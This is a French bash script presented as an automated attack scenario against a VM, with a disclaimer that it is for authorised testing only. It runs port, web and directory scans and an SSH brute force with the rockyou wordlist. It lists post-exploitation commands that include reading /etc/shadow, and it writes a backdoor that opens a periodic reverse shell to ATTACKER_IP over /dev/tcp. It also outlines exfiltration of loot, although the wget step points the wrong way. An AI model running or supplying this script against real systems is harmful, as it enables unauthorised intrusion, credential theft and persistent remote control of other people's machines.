#!/bin/bash
# Exemple de script d'attaque automatisée sur VM
# ⚠️ À utiliser UNIQUEMENT dans des environnements de test autorisés

TARGET="10.10.10.100"
ATTACKER_IP="10.10.10.5"
LISTENER_PORT="4444"

echo "🚀 Démarrage du scénario d'attaque sur $TARGET"
echo "================================================"

# Phase 1: Reconnaissance
echo ""
echo "[Phase 1] 🔍 Reconnaissance"
echo "----------------------------"

echo "[*] Scan de ports initial..."
nmap -sV -sC -p- $TARGET -oN scan_initial.txt

echo "[*] Scan des services web..."
nikto -h http://$TARGET -o nikto_scan.txt

echo "[*] Enumération des répertoires..."
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o gobuster_scan.txt

# Phase 2: Exploitation
echo ""
echo "[Phase 2] 🚀 Exploitation"
echo "--------------------------"

# Détection de vulnérabilités
echo "[*] Vérification de vulnérabilités connues..."
if grep -q "Apache/2.4.18" scan_initial.txt; then
    echo "[!] Apache 2.4.18 détecté - Potentiellement vulnérable"
    echo "[*] Tentative d'exploitation avec Metasploit..."
    # Note: Dans un vrai scénario, vous utiliseriez msfconsole ou l'API
    # msfconsole -x "use exploit/linux/http/apache_mod_cgi_bash_env_exec; set RHOSTS $TARGET; exploit"
fi

# Brute force SSH si nécessaire
echo "[*] Tentative de brute force SSH..."
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://$TARGET -t 4 -o ssh_creds.txt

# Phase 3: Post-Exploitation (si session obtenue)
echo ""
echo "[Phase 3] 🔐 Post-Exploitation"
echo "------------------------------"

# Exemple de commandes à exécuter dans une session
POST_EXPLOIT_COMMANDS=(
    "whoami"
    "id"
    "uname -a"
    "cat /etc/passwd"
    "cat /etc/shadow"
    "sudo -l"
    "find / -perm -4000 2>/dev/null"
    "ps aux | grep root"
    "netstat -tulpn"
    "cat /etc/crontab"
)

echo "[*] Commandes de post-exploitation à exécuter:"
for cmd in "${POST_EXPLOIT_COMMANDS[@]}"; do
    echo "  - $cmd"
done

# Phase 4: Persistance
echo ""
echo "[Phase 4] 🔒 Installation de persistance"
echo "-----------------------------------------"

# Exemple de script de backdoor (à adapter selon la session)
BACKDOOR_SCRIPT="
#!/bin/bash
# Reverse shell périodique
while true; do
    bash -i >& /dev/tcp/$ATTACKER_IP/$LISTENER_PORT 0>&1
    sleep 300
done
"

echo "[*] Script de backdoor généré (à déployer sur la cible)"
echo "$BACKDOOR_SCRIPT" > backdoor.sh

# Phase 5: Exfiltration
echo ""
echo "[Phase 5] 📤 Exfiltration"
echo "-------------------------"

echo "[*] Préparation de l'exfiltration..."
echo "  - Créer un serveur HTTP temporaire: python3 -m http.server 8080"
echo "  - Sur la cible: wget http://$ATTACKER_IP:8080/loot.tar.gz"

echo ""
echo "✅ Scénario terminé"
echo "📊 Consultez les fichiers de sortie pour les résultats détaillés"












